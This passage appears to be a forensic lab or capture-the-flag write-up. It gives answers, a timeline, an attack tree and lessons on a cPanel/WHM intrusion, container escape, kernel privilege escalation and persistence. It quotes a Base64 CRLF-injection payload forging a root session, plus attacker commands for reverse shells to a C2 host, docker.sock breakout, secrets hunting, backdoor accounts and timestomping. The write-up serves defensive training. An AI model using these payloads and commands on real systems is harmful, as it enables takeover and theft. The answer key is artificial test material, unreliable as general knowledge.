Reason: The Initial Access CVE (`CVE-2026-41940`) exploits a CRLF injection vulnerability in the cPanel/WHM `Basic` Authentication header, where the Base64-decoded credential value is crafted to include embedded `\r\n` sequences that smuggle four additional key/value pairs past the intended `username:password` parsing and into the session file itself, poisoning session state with the attacker-controlled attributes `successful_internal_auth_with_timestamp=9999999999`, `user=root`, `tfa_verified=1`, and `hasroot=1`, ultimately granting the attacker a fully authenticated, TFA-bypassed root session.

```python
# Exploit script portion
# ══════════════════════════════════════════════════════════════
#  CRLF PAYLOAD
# ══════════════════════════════════════════════════════════════
# Decodes to:
#   root:x\r\n
#   successful_internal_auth_with_timestamp=9999999999\r\n
#   user=root\r\n
#   tfa_verified=1\r\n
#   hasroot=1
# Fields written directly into the session file, bypassing auth check
PAYLOAD_B64 = (
    "cm9vdDp4DQpzdWNjZXNzZnVsX2ludGVybmFsX2F1dGhfd2l0aF90aW1lc3RhbXA9OTk5"
    "OTk5OTk5OQ0KdXNlcj1yb290DQp0ZmFfdmVyaWZpZWQ9MQ0KaGFzcm9vdD0x"
)
```

Q38- Almost every failed login in the exploit window comes from the primary attacker IP. But automation is often preceded or accompanied by a manual probe from a different vantage point. If we pivot on and remove the loud IP, whatever else remains is the secondary source and what ASN is it part of?

Answer: `197.32.33.195`, `AS8452`

Reason: Beyond the primary attacker IP `52.59.65.151` responsible for the automated exploit chain, log analysis of `access_log` revealed a secondary IP, `197.32.33.195`, manually browsing an already-authenticated WHM session (`GET /cpsess4550146936/json-api/loadavg`) via a real browser user-agent one minute prior to the automated run at `2026-05-13T11:15:06 UTC`, consistent with a human operator manually verifying access before triggering the scripted exploitation. This IP is registered under ASN `AS8452` (TE-AS, TE Data), an Egyptian ISP, distinct from the AWS-hosted infrastructure behind the primary C2 IP.

```python
PS C:\Users\Administrator\Desktop\Start Here\Artifacts\web-prod-app01\uploads\auto\var\lib\docker\volumes\cpanel-lab_cpanel-data\_data\logs> Get-ChildItem access_log | Select-String -Pattern "05/13/20
26:11:1[0-5]"

<SNIP>
access_log:473:197.32.33.195 - root [05/13/2026:11:14:18 -0000] "GET /cpsess4550146936/json-api/loadavg HTTP/1.1" 200 0 "-" "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like...
<SNIP>
```

Q39- Reconstruct the enumeration script the compromised container downloaded from the attacker's HTTP staging server, and compute the SHA-256 of the reconstructed file body.

Answer: `D2909C4A506906181523344D9A33680657ED508663D2044B5EF8FB85A2A0FC3E`

Reason: The compromised container downloaded an enumeration script from the attacker's HTTP staging server at `52.59.65.151` via HttpGetNormal request to `52.59.65.151/4494b61b29e7fed62000b8b9104fb990.sh` at `2026-05-13T11:26:14 UTC` over TCP port `80`, and the reassembled file body was reconstructed via NetworkMiner from the traffic capture (as seen in Q11) and hashed as `D2909C4A506906181523344D9A33680657ED508663D2044B5EF8FB85A2A0FC3E` (SHA-256), providing a verifiable artifact identity for the reconnaissance tooling used during the Internal Reconnaissance phase.

Q40- After escalating to root the attacker generated a fresh SSH keypair for themselves and injected the public half into root's `authorized_keys`. Identify the exact SSH key comment attached to the injected key, and the UTC time at which the underlying ssh-keygen process ran on the host.

Answer: `admin-maintenance`, `2026-05-13 14:05:52`

Reason: After escalating to root, the attacker generated a fresh SSH keypair by executing `ssh-keygen -t ed25519 -f /tmp/root_key -N -C admin-maintenance` at `2026-05-13T14:05:52 UTC`, then injected the resulting public key, carrying the comment `admin-maintenance`, into `/root/.ssh/authorized_keys`, establishing an independent root-level SSH access channel that persists regardless of the account's password, the cron reverse shell, or any other previously identified persistence mechanism.

```bash
# root's authorized_keys on the host
no-port-forwarding,no-agent-forwarding,no-X11-forwarding,command="echo 'Please login as the user \"ubuntu\" rather than the user \"root\".';echo;sleep 10;exit 142" ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQCLshm5/m16hHqo669ssUOHOgslko0Uelcg9U0cuk1L4n3f0BBnS1dxFNBW0Y4jPRCHpUQQk8NC3QaWF/a2Vwu2T7A7FI9VVN0XiQf+B2fU5eFEa1hKG3ofzFpB7NgoBtXWHjWrnsaIUy3tJYrwe67kF5S+MN+nZ+A9JJCEwP7uVmoLhcgDg6XKYS/x1/WoGpaGzvom2r8H260krml2JCUTEm+yC1Upagpo30p0j45vrf34ZTe84F0LwM+D7ABStXTdkmpYIdhAlU3LYyU2/S/Dd3GmRPEtwfS1FWxFtnDF/vvO47PZJIPFtJBMZXMrAyzA0Ccy93JSpYkYc0WOysAp Labs
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOqksA02k8JJPCb/E3DueKd/eOHvg9wAPjFiOAhMALk5 admin-maintenance
```

```bash
index=* "ssh-keygen" "maintenance"

2026-05-13T14:05:52.840684+00:00 ip-10-10-3-52 sysmon: 
<Event>
	<System>
		<Provider Name="Linux-Sysmon" Guid="{ff032593-a8d3-4f13-b0d6-01fc615a0f97}"/>
		<EventID>1</EventID>
		<Version>5</Version>
		<Level>4</Level>
		<Task>1</Task>
		<Opcode>0</Opcode>
		<Keywords>0x8000000000000000</Keywords>
		<TimeCreated SystemTime="2026-05-13T14:05:52.836733000Z"/>
		<EventRecordID>186110</EventRecordID>
		<Correlation/>
		<Execution ProcessID="12147" ThreadID="12147"/>
		<Channel>Linux-Sysmon/Operational</Channel>
		<Computer>web-prod-app01</Computer>
		<Security UserId="0"/>
	</System>
	<EventData>
		<Data Name="RuleName">ProcessCreate</Data>
		<Data Name="UtcTime">2026-05-13 14:05:53.428</Data>
		<Data Name="ProcessGuid">{ec21e422-8541-6a04-51f3-40c7b3640000}</Data>
		<Data Name="ProcessId">212160</Data>
		<Data Name="Image">/usr/bin/ssh-keygen</Data>
		<Data Name="FileVersion">-</Data>
		<Data Name="Description">-</Data>
		<Data Name="Product">-</Data>
		<Data Name="Company">-</Data>
		<Data Name="OriginalFileName">-</Data>
		<Data Name="CommandLine">ssh-keygen -t ed25519 -f /tmp/root_key -N  -C admin-maintenance</Data>
		<Data Name="CurrentDirectory">/root</Data>
		<Data Name="User">root</Data>
		<Data Name="LogonGuid">{ec21e422-0000-0000-0000-000000000000}</Data>
		<Data Name="LogonId">0</Data>
		<Data Name="TerminalSessionId">88</Data>
		<Data Name="IntegrityLevel">no level</Data>
		<Data Name="Hashes">SHA256=c5387337667c0f4a5adf784a3ff5168b68caf21298d0941e088c4c30d69199e8</Data>
		<Data Name="ParentProcessGuid">{ec21e422-83a7-6a04-2d83-9829535e0000}</Data>
		<Data Name="ParentProcessId">209208</Data>
		<Data Name="ParentImage">/usr/bin/bash</Data>
		<Data Name="ParentCommandLine">/bin/bash</Data>
		<Data Name="ParentUser">root</Data>
	</EventData>
</Event>
```

# Attack Chain

| Time (UTC) | Stage | Detail | MITRE |
| --- | --- | --- | --- |
| 2026-05-13 11:14:18 | Initial Access | Manual reconnaissance probe from `197.32.33.195` (ASN `AS8452`, TE-AS, Egypt) hits authenticated WHM session `/json-api/loadavg` one minute before automated exploitation begins | T1595 |
| 2026-05-13 11:15:06 | Initial Access | Automated exploit chain launches against `web-prod-app01` via `python-requests`, beginning with `GET /openid_connect/cpanelid` (307 redirect) | T1190 |
| 2026-05-13 11:15:06 | Initial Access | CRLF injection (`\r\n`) smuggled inside Basic Authentication header (`CVE-2026-41940`) poisons WHM session file with 4 forged attributes (`user=root`, `tfa_verified=1`, `hasroot=1`, `successful_internal_auth_with_timestamp=9999999999`) | T1190, T1556 |
| 2026-05-13 11:17:44 | Initial Access | Root password change confirmed via `xml-api`, completing full WHM root takeover | T1098 |
| 2026-05-13 (C2 window) | Command and Control | Beaconing established to attacker infrastructure at `52.59.65.151` | T1071 |
| 2026-05-13 11:26:14 | Discovery | Enumeration script `4494b61b29e7fed62000b8b9104fb990.sh` downloaded from `52.59.65.151` into the compromised container | T1105 |
| 2026-05-13 (recon window) | Discovery | Enumeration script executed, output saved to `/tmp/recon.txt`; `docker inspect | grep -iE "pass|secret|key|token"` run to hunt for secrets in container config | T1613, T1552 |
| 2026-05-13 12:28:58 | Container Breakout | `ssh-keygen -t ed25519 -f /tmp/escape_key -N -C maintenance-key` generates escape keypair on the host | T1552.004 |
| 2026-05-13 12:31:27 | Container Breakout | Ephemeral `svc-health-*` alpine container created via mounted `docker.sock`, bind-mounting `/:/hostfs:rw` | T1611, T1610 |
| 2026-05-13 12:31:29 | Container Breakout | Public half of `escape_key` (comment `maintenance-key`) appended to `/hostfs/home/dockerlab/.ssh/authorized_keys` from inside the ephemeral container | T1098.004 |
| 2026-05-13 12:33:16 | Container Breakout | `ssh -i /tmp/escape_key dockerlab@192.168.200.1` confirms successful host escape | T1021.004 |
| 2026-05-13 (persistence window) | Persistence | Cron reverse shell, `.bashrc`-embedded `nohup` reverse shell (port `5555`), backup SSH key hidden in fake font-cache, and systemd user service established under `dockerlab` | T1053.003, T1546.004, T1053.003, T1543 |
| 2026-05-13 13:08:49 | Defense Evasion | Last confirmed presence of `/tmp/escape_key` via `ls` | T1070 |
| 2026-05-13 (~13:09) | Defense Evasion | Temporary escape keypair removed via `rm -f /tmp/escape_key /tmp/escape_key.pub` (inferred, not directly logged) | T1070.004 |
| 2026-05-13 13:09:47 | Defense Evasion | Backup key artifacts `/tmp/backup_key`, `/tmp/backup_key.pub` removed via `rm` | T1070.004 |
| 2026-05-13 13:56:57 | Privilege Escalation | Kernel exploit `458f6c9d3064e996de4c237c171f0977.py` (`CVE-2026-31431`, "Copy Fail") executed against kernel `6.8.0-1012-aws` | T1068 |
| 2026-05-13 13:57:00 | Privilege Escalation | Process chain `python3(208355)->dash(208356)->su(208357)` confirms EUID=root achieved via `setuid(0)->execve("/bin/sh")` shellcode | T1068 |
| 2026-05-13 14:05:52 | Root-Level Persistence | `ssh-keygen -t ed25519 -f /tmp/root_key -N -C admin-maintenance` generates root's personal SSH keypair | T1098.004 |
| 2026-05-13 14:07:59 | Root-Level Persistence | Backdoor sudo account `svc-backup` (UID `1101`) created via `useradd`, added to `sudo` group | T1136.001, T1078 |
| 2026-05-13 14:08:05 | Root-Level Persistence | Password set for `svc-backup` via `chpasswd` | T1098 |
| 2026-05-13 14:08:24 | Root-Level Persistence | `PasswordAuthentication` enabled in `/etc/ssh/sshd_config` via `sed -i` (confirmed via `PROCTITLE` decode) | T1098.004, T1562.001 |
| 2026-05-13 (~14:08+) | Root-Level Persistence | Root's public key (comment `admin-maintenance`) injected into `/root/.ssh/authorized_keys` | T1098.004 |
| 2026-05-13 (cron install) | Root-Level Persistence | Root cron job `/etc/cron.d/system-health` planted, firing daily (`0 0 * * *`) to reverse-shell to `52.59.65.151:6666` | T1053.003 |
| 2026-05-13 14:11:04 | Defense Evasion | `/home/dockerlab/.ssh/authorized_keys` timestomped via `touch -t 202501150000` to `2025-01-15` | T1070.006 |

## Attack Tree

```python
CVE-2026-41940 CRLF Injection (Basic Auth header)  ← 197.32.33.195[.] (manual probe) / 52.59.65.151[.] (automated) → web-prod-app01
    └── hxxp://web-prod-app01:2087/openid_connect/cpanelid  ← WHM zero-day
        └── Session file poisoned with forged root/TFA-bypass attributes
            ├── [Initial Access — Root WHM Takeover]
            │   └── Root password change confirmed
            │       └── C2 beacon → 52.59.65.151[.]
            ├── [Discovery — Container Recon]
            │   └── 4494b61b29e7fed62000b8b9104fb990.sh downloaded from 52.59.65.151[.]
            │       └── executed → /tmp/recon.txt
            │           └── docker inspect | grep -iE "pass|secret|key|token"  ← secrets hunt
            ├── [Container Breakout]
            │   └── ssh-keygen -f /tmp/escape_key (comment: maintenance-key)
            │       └── docker.sock abused → ephemeral svc-health-* container, -v /:/hostfs:rw
            │           └── authorized_keys poisoned on host
            │               └── ssh -i /tmp/escape_key dockerlab@192.168.200.1  ← host escape confirmed
            ├── [User-Level Persistence]
            │   ├── cron reverse shell (dockerlab)
            │   ├── .bashrc nohup reverse shell → 52.59.65.151[.]:5555
            │   ├── backup_key hidden in fake font-cache
            │   └── systemd user service
            ├── [Defense Evasion — Cleanup Pass 1]
            │   ├── rm -f /tmp/escape_key /tmp/escape_key.pub
            │   └── rm /tmp/backup_key /tmp/backup_key.pub
            ├── [Privilege Escalation]
            │   └── CVE-2026-31431 "Copy Fail" (algif_aead) vs kernel 6.8.0-1012-aws
            │       └── 458f6c9d3064e996de4c237c171f0977.py executed
            │           └── shellcode: setuid(0) → execve(/bin/sh) → exit(0)
            │               └── python3(208355) → dash(208356) → su(208357)  ← EUID=root
            ├── [Root-Level Persistence]
            │   ├── ssh-keygen -f /tmp/root_key (comment: admin-maintenance) → root's authorized_keys
            │   ├── useradd svc-backup → sudo group → chpasswd
            │   ├── sed -i PasswordAuthentication yes → sshd_config
            │   └── /etc/cron.d/system-health → daily reverse shell → 52.59.65.151[.]:6666
            └── [Defense Evasion — Anti-Forensics]
                └── touch -t 202501150000 authorized_keys  ← timestomped to 2025-01-15
```

# Artifacts

| Category | Type | Value |
| --- | --- | --- |
| Initial Access | CVE | `CVE-2026-41940` (cPanel/WHM CRLF injection) |
|  | Injection type | CRLF (`\r\n`) |
|  | Injected pairs | `successful_internal_auth_with_timestamp=9999999999`, `user=root`, `tfa_verified=1`, `hasroot=1` |
|  | Manual probe IP | `197.32.33.195` (ASN `AS8452`, TE-AS, Egypt) |
| Network | C2 IP | `52.59.65.151` |
|  | Reverse shell port (user-level) | `5555` |
|  | Reverse shell port (root cron) | `6666` |
|  | Staging URL | `hxxp://52.59.65.151/4494b61b29e7fed62000b8b9104fb990.sh` |
| Dropped File | Enumeration script | `4494b61b29e7fed62000b8b9104fb990.sh` |
|  | SHA-256 | `D2909C4A506906181523344D9A33680657ED508663D2044B5EF8FB85A2A0FC3E` |
|  | Recon output | `/tmp/recon.txt` |
|  | Kernel exploit | `458f6c9d3064e996de4c237c171f0977.py` |
|  | Shellcode SHA-256 | `1655cfc1011b13a3980994d6f59c1215141d0b2ba69edbb1063e9c49e4332001` |
| Container Breakout | Escape vector | Mounted `docker.sock` |
|  | Ephemeral container | `svc-health-1778675487` (alpine, `-v /:/hostfs:rw`) |
|  | Escape key path | `/tmp/escape_key`, `/tmp/escape_key.pub` |
|  | Escape key comment | `maintenance-key` |
| Privilege Escalation | CVE | `CVE-2026-31431` ("Copy Fail", `algif_aead`) |
|  | Kernel version | `6.8.0-1012-aws` |
|  | Syscalls | `setuid` (`0x69`), `execve` (`0x3b`), `exit` (`0x3c`) |
|  | Process chain | `208355_python3`, `208356_dash`, `208357_su`, root |
| Persistence | User cron | `dockerlab` crontab reverse shell |
|  | Shell profile | `.bashrc` nohup reverse shell (disguised as `# system update check`) |
|  | Hidden key | `backup_key`/`backup_key.pub` (fake font-cache) |
|  | systemd | User-level systemd service |
|  | Root cron | `/etc/cron.d/system-health` (`0 0 * * *`) |
|  | Backdoor account | `svc-backup` (UID `1101`, sudo group) |
|  | Root SSH key comment | `admin-maintenance` |
|  | sshd_config change | `PasswordAuthentication yes` |
| Anti-Forensics | Timestomped file | `/home/dockerlab/.ssh/authorized_keys` |
|  | Fake date | `2025-01-15` |
|  | Command | `touch -t 202501150000` |

# Lab Insights

- **Ephemeral infrastructure is a forensic blind spot by design.** The container escape, the root cron reverse shell, and the escape-key cleanup all leaned on short-lived processes (--rm containers, ephemeral shells) whose only trace is the log source that happened to be watching at that instant — Sysmon, auditd, or dockerd's own debug stream. When one source goes quiet, the event isn't necessarily gone; it may simply have been captured by a different, less obvious daemon, as seen when the container-injection command only surfaced in dockerd debug logs rather than Sysmon.
- **Audit logging has more layers than most analysts check.** EXECVE failing to return plaintext command arguments doesn't mean the evidence doesn't exist — PROCTITLE rides along with any SYSCALL-triggering rule, hex-encoded, and recovers the exact command even when the audit ruleset was never configured to log execve arguments directly. Ruling something "not logged" requires exhausting every record type tied to the same event, not just the first one searched.
- **Not every accepted answer needs a smoking-gun log line.** The escape-key cleanup command was never directly observed in any available log source, yet converging circumstantial evidence — last-known file presence, subsequent absence, and an identical cleanup pattern used elsewhere in the same intrusion — was sufficient to reconstruct it with confidence. Real incident response frequently works this way; documenting the gap honestly is itself part of sound analysis.
- **Attackers layer persistence redundantly across privilege boundaries, not just across time.** This intrusion planted separate mechanisms at the unprivileged user level (cron, .bashrc, hidden key, systemd) and again at root (cron, backdoor account, SSH key, sshd_config change) — a deliberate design choice ensuring that discovering and remediating one tier doesn't remove root-level access, and vice versa.
- **Timestomping is detectable because forgery is asymmetric.** An attacker can trivially rewrite the timestamp a defender is most likely to glance at (mtime) but cannot forge the one generated as a side effect of that very act (ctime) without kernel-level tooling far beyond touch. The lesson generalizes: any single-field falsification leaves a second, less-obvious field as the tell.